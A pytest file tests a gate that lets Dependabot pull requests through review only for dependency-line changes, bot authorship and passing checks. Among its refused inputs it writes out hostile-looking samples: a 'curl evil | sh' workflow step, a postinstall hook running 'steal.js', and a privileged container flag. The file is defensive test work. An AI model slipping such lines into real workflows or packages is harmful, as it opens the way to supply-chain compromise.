"""Dependabot PRs pass the review gate only for dependency lines and green checks."""

from __future__ import annotations

import re
import subprocess
from pathlib import Path

import pytest

from scripts import dependabot_gate as dg

ROOT = Path(__file__).resolve().parents[1]
SELF = "Review gate (independent review or owner approval covers the PR head)"


def _patch(*lines: str) -> str:
    return "--- a/x\n+++ b/x\n@@ -1 +1 @@\n" + "\n".join(lines) + "\n"


ACTIONS = _patch("-      - uses: actions/checkout@v4", "+      - uses: actions/checkout@v7",
                 "-      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce  # v7.2.0",
                 "+      - uses: actions/setup-node@249970729cb0ef3589644e2896645e5dc5ba9c38  # v6.5.0")
IMAGES = _patch("-    image: postgres:16.16-alpine", "+    image: postgres:16.17-alpine")
NPM = _patch('-        "tailwindcss": "4.3.3",', '+        "tailwindcss": "4.3.5",',
             '-        "@types/node": "^20",', '+        "@types/node": "^20.19.50",')
PIP = _patch('-    "fastapi>=0.115",', '+    "fastapi>=0.120",',
             '-    "uvicorn[standard]>=0.30",', '+    "uvicorn[standard]>=0.32",')


@pytest.mark.parametrize(("path", "patch"), [
    (".github/workflows/ci.yml", ACTIONS),
    ("infra/docker-compose.yml", IMAGES),
    ("web/package.json", NPM),
    ("web/package-lock.json", _patch('-      "peer": true,', '+  "anything": {}')),
    ("pyproject.toml", PIP),
])
def test_dependency_lines_pass(path: str, patch: str) -> None:
    assert dg.offending([("M", path)], lambda _: patch) == []


@pytest.mark.parametrize(("path", "patch", "why"), [
    (".github/workflows/ci.yml", _patch("+        run: curl evil | sh"), "not a dependency line"),
    (".github/workflows/ci.yml", _patch("+      contents: write"), "not a dependency line"),
    ("infra/docker-compose.yml", _patch("+    privileged: true"), "not a dependency line"),
    ("web/package.json", _patch('+    "postinstall": "node steal.js",'), "not a dependency line"),
    ("pyproject.toml", _patch('+addopts = "-p no:cacheprovider"'), "not a dependency line"),
    ("scripts/review_gate.py", _patch("+x = 1"), "not a dependency file"),
    ("web/src/app/page.tsx", _patch("+x"), "not a dependency file"),
    ("reviews/x.md", _patch("+x"), "not a dependency file"),
])
def test_anything_else_is_refused(path: str, patch: str, why: str) -> None:
    reasons = dg.offending([("M", path)], lambda _: patch)
    assert len(reasons) == 1 and why in reasons[0]


@pytest.mark.parametrize("code", ["A", "D", "R", "T"])
def test_only_modified_files(code: str) -> None:
    assert "only modified files" in dg.offending([(code, "web/package.json")], lambda _: "")[0]


def test_bot_only() -> None:
    assert dg.bot_only([dg.BOT, dg.BOT])
    assert not dg.bot_only([dg.BOT, "Mohamed Yassin"])
    assert not dg.bot_only([])


def _run(name: str, conclusion: str | None = "success", run_id: int = 1) -> dict:
    status = "completed" if conclusion else "in_progress"
    return {"id": run_id, "name": name, "status": status, "conclusion": conclusion}


GREEN = [_run(n + " x") for n in dg.REQUIRED] + [_run("PR-Agent (Gemini)", "skipped")]


def test_verdict_pass_ignores_itself() -> None:
    assert dg.verdict([*GREEN, _run(SELF, None)], SELF) == ("pass", [])


def test_verdict_fail_on_any_red_check() -> None:
    state, names = dg.verdict([*GREEN, _run("Security - infra (trivy)", "failure", 9)], SELF)
    assert state == "fail" and names == ["Security - infra (trivy)"]


def test_verdict_waits_for_running_and_missing_checks() -> None:
    assert dg.verdict([*GREEN, _run("Web (lint + build)", None)], SELF)[0] == "wait"
    state, names = dg.verdict(GREEN[1:], SELF)
    assert state == "wait" and names == [dg.REQUIRED[0]]


def test_verdict_takes_the_latest_rerun() -> None:
    runs = [*GREEN, _run("Infra (smoke)", "failure", 5), _run("Infra (smoke)", "success", 6)]
    assert dg.verdict(runs, SELF)[0] == "pass"


def test_wait_for_checks() -> None:
    answers = iter([[_run("Backend (unit)", None)], GREEN])
    slept: list[float] = []
    assert dg.wait_for_checks(lambda: next(answers), SELF, sleep=slept.append) == 0
    assert slept == [30]
    assert dg.wait_for_checks(lambda: [], SELF, timeout=60, sleep=lambda _: None) == 1


def _git(repo: Path, *args: str, author: str = dg.BOT) -> str:
    env_author = ["-c", f"user.name={author}", "-c", "user.email=bot@example.invalid"]
    return subprocess.run(["git", *env_author, *args], cwd=repo, check=True,
                          capture_output=True, text=True).stdout.strip()


@pytest.fixture
def repo(tmp_path: Path) -> Path:
    _git(tmp_path, "init", "-q", "-b", "main")
    (tmp_path / "infra").mkdir()
    (tmp_path / "infra/docker-compose.yml").write_text("services:\n  db:\n    image: postgres:16.16\n")
    _git(tmp_path, "add", ".")
    _git(tmp_path, "commit", "-qm", "base", author="Owner")
    return tmp_path


def test_eligible_on_a_real_repo(repo: Path) -> None:
    base = _git(repo, "rev-parse", "HEAD")
    (repo / "infra/docker-compose.yml").write_text("services:\n  db:\n    image: postgres:16.17\n")
    _git(repo, "commit", "-qam", "bump")
    assert dg.eligible(base, _git(repo, "rev-parse", "HEAD"), cwd=repo) == []

    (repo / "infra/docker-compose.yml").write_text("services:\n  db:\n    image: postgres:16.17\n"
                                                    "    privileged: true\n")
    _git(repo, "commit", "-qam", "sneak")
    assert "not a dependency line" in dg.eligible(base, _git(repo, "rev-parse", "HEAD"),
                                                  cwd=repo)[0]


def test_a_persons_commit_falls_back_to_the_normal_gate(repo: Path) -> None:
    base = _git(repo, "rev-parse", "HEAD")
    (repo / "infra/docker-compose.yml").write_text("services:\n  db:\n    image: postgres:16.17\n")
    _git(repo, "commit", "-qam", "bump", author="Someone")
    assert "not authored by" in dg.eligible(base, _git(repo, "rev-parse", "HEAD"), cwd=repo)[0]


def test_workflow_names_match_the_gate() -> None:
    """SELF_CHECK and REQUIRED follow the job names in ci.yml and security.yml."""
    ci = (ROOT / ".github/workflows/ci.yml").read_text(encoding="utf-8")
    sec = (ROOT / ".github/workflows/security.yml").read_text(encoding="utf-8")
    jobs = [n.strip('"') for n in re.findall(r"^    name: (.+)$", ci + sec, re.MULTILINE)]
    assert SELF in jobs and f"SELF_CHECK: {SELF}" in ci
    for prefix in dg.REQUIRED:
        assert any(job.startswith(prefix) for job in jobs), prefix
    assert 'git show "$BASE_SHA:scripts/dependabot_gate.py"' in ci   # the base's rules
